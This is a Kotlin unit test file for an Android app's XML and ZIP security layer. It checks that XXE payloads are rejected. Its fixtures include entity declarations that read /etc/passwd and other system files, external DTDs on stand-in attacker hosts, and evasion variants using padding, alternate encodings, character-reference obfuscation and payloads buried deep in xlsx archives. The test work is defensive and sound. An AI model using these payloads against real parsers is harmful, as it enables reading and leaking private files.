/*
 * Copyright (C) 2026 Hleb Kukleuski <hlebkukleuskiprojectssupport@gmail.com>
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program. If not, see <https://gnu.org>.
 */

package me.hlebkukleuski.fullfilestudio.core.security

import android.os.ParcelFileDescriptor
import java.io.ByteArrayOutputStream
import java.io.FileOutputStream
import java.nio.ByteBuffer
import java.nio.charset.Charset
import java.nio.charset.StandardCharsets
import java.util.Random
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream
import me.hlebkukleuski.fullfilestudio.core.engine.DetectedFormat
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [35])
class XmlAndHeaderSecurityTest {

    @get:Rule
    val tempFolder = TemporaryFolder()

    @Test
    fun xmlSecurityParsesBenignDomAndRejectsDtdAndExternalEntitiesAcrossEncodingsAndArbitraryPadding() {
        val benign = "<materialx version=\"1.38\"><standard_surface name=\"Body\">Metal</standard_surface></materialx>"
            .toByteArray(StandardCharsets.UTF_8)
        val doc = XmlSecurity.parseSecureDom(benign)
        assertEquals("materialx", doc.documentElement.tagName)
        assertEquals("1.38", doc.documentElement.getAttribute("version"))

        val xxeUtf8 = """
            <?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE materialx [
              <!ENTITY leak SYSTEM "file:///etc/passwd">
            ]>
            <materialx>&leak;</materialx>
        """.trimIndent().toByteArray(StandardCharsets.UTF_8)
        try {
            XmlSecurity.parseSecureDom(xxeUtf8)
            fail("Expected SecurityException for UTF-8 XXE DOCTYPE")
        } catch (expected: SecurityException) {
            assertTrue(expected.message?.contains("XXE") == true || expected.message?.contains("DTD") == true)
        }

        val xxeUtf16Le = byteArrayOf(0xFF.toByte(), 0xFE.toByte()) +
            "<!DOCTYPE COLLADA [<!ENTITY xxe SYSTEM \"http://attacker.invalid/pwn\">]><COLLADA/>"
                .toByteArray(StandardCharsets.UTF_16LE)
        try {
            XmlSecurity.parseSecureDom(xxeUtf16Le)
            fail("Expected SecurityException for UTF-16LE XXE DOCTYPE")
        } catch (expected: SecurityException) {
            assertTrue(expected.message!!.isNotBlank())
        }

        /* Stateful FSA must catch <!ENTITY and <!DOCTYPE padded with > 20,000 spaces or comments */
        val wideSpaceEntity = ("<!DOCTYPE root [<!ENTITY xxe" + " ".repeat(24_000) + "SYSTEM \"file:///etc/passwd\">]><root/>")
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue(
            "Stateful FSA must block <!ENTITY with 24 KB internal whitespace padding",
            XmlSecurity.containsDangerousXmlDeclarations(wideSpaceEntity)
        )
        try {
            XmlSecurity.parseSecureDom(wideSpaceEntity)
            fail("Expected SecurityException for whitespace-padded <!ENTITY>")
        } catch (_: SecurityException) {}

        val wideCommentDoctype = ("<!DOCTYPE root <!--" + "x".repeat(40_000) + "--> SYSTEM \"https://evil.invalid/ext.dtd\"><root/>")
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue(
            "Stateful FSA must block <!DOCTYPE containing 40 KB internal comment before SYSTEM",
            XmlSecurity.containsDangerousXmlDeclarations(wideCommentDoctype)
        )

        /* UTF-32LE & UTF-32BE BOTH with BOM and WITHOUT BOM (Appendix F.1) */
        val utf32Le = Charset.forName("UTF-32LE")
        val utf32Be = Charset.forName("UTF-32BE")
        val payload = "<!DOCTYPE svg SYSTEM \"http://evil.invalid/xxe.dtd\"><svg/>"

        val bomUtf32Le = byteArrayOf(0xFF.toByte(), 0xFE.toByte(), 0x00, 0x00) + payload.toByteArray(utf32Le)
        val noBomUtf32Le = payload.toByteArray(utf32Le)
        val bomUtf32Be = byteArrayOf(0x00, 0x00, 0xFE.toByte(), 0xFF.toByte()) + payload.toByteArray(utf32Be)
        val noBomUtf32Be = payload.toByteArray(utf32Be)
        val noBomUtf16Le = payload.toByteArray(StandardCharsets.UTF_16LE)
        val noBomUtf16Be = payload.toByteArray(StandardCharsets.UTF_16BE)

        assertTrue("Must detect BOM UTF-32LE XXE", XmlSecurity.containsDangerousXmlDeclarations(bomUtf32Le))
        assertTrue("Must detect BOM-less UTF-32LE XXE", XmlSecurity.containsDangerousXmlDeclarations(noBomUtf32Le))
        assertTrue("Must detect BOM UTF-32BE XXE", XmlSecurity.containsDangerousXmlDeclarations(bomUtf32Be))
        assertTrue("Must detect BOM-less UTF-32BE XXE", XmlSecurity.containsDangerousXmlDeclarations(noBomUtf32Be))
        assertTrue("Must detect BOM-less UTF-16LE XXE", XmlSecurity.containsDangerousXmlDeclarations(noBomUtf16Le))
        assertTrue("Must detect BOM-less UTF-16BE XXE", XmlSecurity.containsDangerousXmlDeclarations(noBomUtf16Be))

        /* XML 1.0 §4.5 numeric character reference bypasses inside <!ENTITY> & <!DOCTYPE> + relative SYSTEM DTD */
        val charRefBillionLaughs = """<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [<!ENTITY a "x"><!ENTITY b "&#x26;a;&#38;a;">]><svg/>"""
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue("Must block &#x26; / &#38; recursive entity expansion", XmlSecurity.containsDangerousXmlDeclarations(charRefBillionLaughs))

        val charRefParamEntity = """<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [<!ENTITY a "&#x25;pe;">]><svg/>"""
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue("Must block &#x25; parameter entity reference", XmlSecurity.containsDangerousXmlDeclarations(charRefParamEntity))

        val charRefObfuscatedUri = """<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [<!ENTITY a "&#x66;ile:///etc/passwd">]><svg/>"""
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue("Must block &#x66;ile: URI obfuscation", XmlSecurity.containsDangerousXmlDeclarations(charRefObfuscatedUri))

        val relativeSystemDtd = "<!DOCTYPE root SYSTEM \"secret.dtd\"><root/>".toByteArray(StandardCharsets.UTF_8)
        assertTrue("Must reject relative SYSTEM DTD", XmlSecurity.containsDangerousXmlDeclarations(relativeSystemDtd))

        /* parseSecureDom nextToken() must preserve built-in entities & CDATA while rejecting DOCTYPE */
        val cdataAndPredefined = "<doc attr=\"a&amp;b\">Hello &lt;world&gt; <![CDATA[<raw>&tag</raw>]]> &#x41;</doc>"
            .toByteArray(StandardCharsets.UTF_8)
        val parsedDoc = XmlSecurity.parseSecureDom(cdataAndPredefined)
        assertEquals("a&b", parsedDoc.documentElement.getAttribute("attr"))
        assertEquals("Hello <world> <raw>&tag</raw> A", parsedDoc.documentElement.textContent)

        /* Prolog scanner must stop as soon as <root> opens without scanning multi-MB body */
        val scanner = XmlSecurity.StreamingDeclarationScanner(allowCatalogPublicDoctype = false)
        val prologAndRoot = "<?xml version=\"1.0\"?><!-- ok --><worksheet><row>data</row>".toByteArray(StandardCharsets.UTF_8)
        assertFalse(scanner.feedBytes(prologAndRoot))
        assertTrue("Scanner must mark rootElementReached upon entering <worksheet>", scanner.rootElementReached)

        /* Non-ASCII Unicode root element (<книга>) + CDATA + attributes must parse cleanly in both DOM and PullParser */
        val cyrillicCdataXml = "<?xml version=\"1.0\" encoding=\"UTF-8\"?><книга раздел=\"наука&amp;техника\"><![CDATA[Текст с <тегами> и <!ENTITY ignored>]]></книга>"
            .toByteArray(StandardCharsets.UTF_8)
        assertFalse(
            "Valid UTF-8 XML with Cyrillic root element and CDATA must never be flagged as dangerous",
            XmlSecurity.containsDangerousXmlDeclarations(cyrillicCdataXml, allowCatalogPublicDoctype = false)
        )
        val cyrillicDom = XmlSecurity.parseSecureDom(cyrillicCdataXml)
        assertEquals("книга", cyrillicDom.documentElement.tagName)
        assertEquals("наука&техника", cyrillicDom.documentElement.getAttribute("раздел"))
        assertEquals("Текст с <тегами> и <!ENTITY ignored>", cyrillicDom.documentElement.textContent)

        val pull = XmlSecurity.openSecurePullParser(cyrillicCdataXml, "UTF-8", namespaceAware = true)
        var sawStart = false
        var textAccum = ""
        var ev = pull.eventType
        while (ev != org.xmlpull.v1.XmlPullParser.END_DOCUMENT) {
            if (ev == org.xmlpull.v1.XmlPullParser.START_TAG && pull.name == "книга") sawStart = true
            if (ev == org.xmlpull.v1.XmlPullParser.TEXT) textAccum += pull.text.orEmpty()
            ev = pull.next()
        }
        assertTrue(sawStart)
        assertEquals("Текст с <тегами> и <!ENTITY ignored>", textAccum)
    }

    @Test
    fun maliciousHeaderSanitizerScansBeyond96EntriesAndBeyond32KbEntryPrefixInCentralDirectory() {
        val evilZipBytes = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("scene.dae"))
                zos.write(
                    """
                    <?xml version="1.0"?>
                    <!DOCTYPE COLLADA [<!ENTITY xxe SYSTEM "file:///etc/hosts">]>
                    <COLLADA>&xxe;</COLLADA>
                    """.trimIndent().toByteArray(StandardCharsets.UTF_8)
                )
                zos.closeEntry()
            }
        }.toByteArray()

        val evilReport = MaliciousHeaderSanitizer.inspect(ByteBuffer.wrap(evilZipBytes), DetectedFormat.DOCX)
        assertFalse("Deflated XML XXE inside ZIP must be blocked", evilReport.isSafe)

        /* Build an .xlsx with 120 clean worksheets followed by worksheet #121 containing 64 KB comment before XXE */
        val manySheetsXlsx = tempFolder.newFile("many_sheets_xxe.xlsx")
        val randomBanner = ByteArray(72_000).also { Random(42L).nextBytes(it) }
        ZipOutputStream(FileOutputStream(manySheetsXlsx)).use { zos ->
            zos.putNextEntry(ZipEntry("xl/media/banner.bin"))
            zos.write(randomBanner)
            zos.closeEntry()

            for (sheetIdx in 1..120) {
                zos.putNextEntry(ZipEntry("xl/worksheets/sheet$sheetIdx.xml"))
                zos.write("<worksheet><sheetData><row r=\"1\"><c r=\"A1\"><v>$sheetIdx</v></c></row></sheetData></worksheet>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }

            zos.putNextEntry(ZipEntry("xl/worksheets/sheet121.xml"))
            val deepComment = "<?xml version=\"1.0\"?><!--" + "pad_".repeat(18_000) + "-->"
            val xxeTail = "<!DOCTYPE worksheet [<!ENTITY secret SYSTEM \"file:///data/system/packages.xml\">]><worksheet>&secret;</worksheet>"
            zos.write((deepComment + xxeTail).toByteArray(StandardCharsets.UTF_8))
            zos.closeEntry()
        }

        ParcelFileDescriptor.open(manySheetsXlsx, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val header4k = ByteBuffer.wrap(manySheetsXlsx.inputStream().use { it.readNBytes(4096) })
            val deepReport = MaliciousHeaderSanitizer.inspectDescriptor(
                pfd.fileDescriptor,
                header4k,
                DetectedFormat.XLSX
            )
            assertFalse(
                "Central Directory streaming scan must catch XXE in 121st XML entry after > 72 KB comment",
                deepReport.isSafe
            )
        }

        val cleanZipBytes = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("scene.dae"))
                zos.write("<COLLADA version=\"1.4.1\"><asset><!-- <!ENTITY ignored_in_comment> --></asset></COLLADA>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()

        val cleanReport = MaliciousHeaderSanitizer.inspect(ByteBuffer.wrap(cleanZipBytes), DetectedFormat.DOCX)
        assertTrue("Clean compressed XML (including literal <!ENTITY inside XML comment) must pass", cleanReport.isSafe)
    }

    @Test
    fun xmlSecurityEnforcesCodepointSurrogatesControlCharsAndAllowsSupplementaryEmoji() {
        val surrogateDecl = "<!DOCTYPE svg [<!ENTITY x \"&#xD800;\"> SYSTEM \"http://evil.invalid/x.dtd\"]><svg/>"
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue(
            "Invalid surrogate numeric char ref inside declaration must be blocked",
            XmlSecurity.containsDangerousXmlDeclarations(surrogateDecl)
        )

        val controlDecl = "<!DOCTYPE svg [<!ENTITY c \"&#x0B;\">]><svg/>"
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue(
            "Invalid XML 1.0 control char ref &#x0B; must be rejected",
            XmlSecurity.containsDangerousXmlDeclarations(controlDecl)
        )

        val supplementaryXml = "<note>Valid supplementary emoji: &#x1F600;</note>"
            .toByteArray(StandardCharsets.UTF_8)
        assertFalse(XmlSecurity.containsDangerousXmlDeclarations(supplementaryXml))
        val parsed = XmlSecurity.parseSecureDom(supplementaryXml)
        assertEquals("Valid supplementary emoji: \uD83D\uDE00", parsed.documentElement.textContent)
    }

    @Test
    fun headerSanitizerScansHtmlInsideZipAndFallsBackToLfhStreamingWithoutCentralDirectory() {
        val htmlXxeZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("viewer/page.html"))
                zos.write("<!DOCTYPE html [<!ENTITY steal SYSTEM \"file:///etc/passwd\">]><html><body>&steal;</body></html>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()

        val htmlReport = MaliciousHeaderSanitizer.inspect(ByteBuffer.wrap(htmlXxeZip), DetectedFormat.ZIP)
        assertFalse("ZIP HTML entry containing XXE ENTITY must be blocked", htmlReport.isSafe)

        val xmlXxeZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("word/document.xml"))
                zos.write("<!DOCTYPE doc [<!ENTITY leak SYSTEM \"http://attacker.invalid/d\">]><doc>&leak;</doc>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()

        // Strip Central Directory + EOCD signature ("PK\x01\x02") so LFH sequential fallback is exercised.
        var cdOffset = -1
        for (i in 0 until xmlXxeZip.size - 4) {
            if (xmlXxeZip[i] == 0x50.toByte() &&
                xmlXxeZip[i + 1] == 0x4B.toByte() &&
                xmlXxeZip[i + 2] == 0x01.toByte() &&
                xmlXxeZip[i + 3] == 0x02.toByte()
            ) {
                cdOffset = i
                break
            }
        }
        assertTrue("ZIP must contain Central Directory marker in test fixture", cdOffset > 0)
        val truncatedCdZip = xmlXxeZip.copyOfRange(0, cdOffset)
        val lfhReport = MaliciousHeaderSanitizer.inspect(ByteBuffer.wrap(truncatedCdZip), DetectedFormat.DOCX)
        assertFalse("LFH streaming fallback must still catch XXE when ZIP Central Directory is missing", lfhReport.isSafe)
    }
}
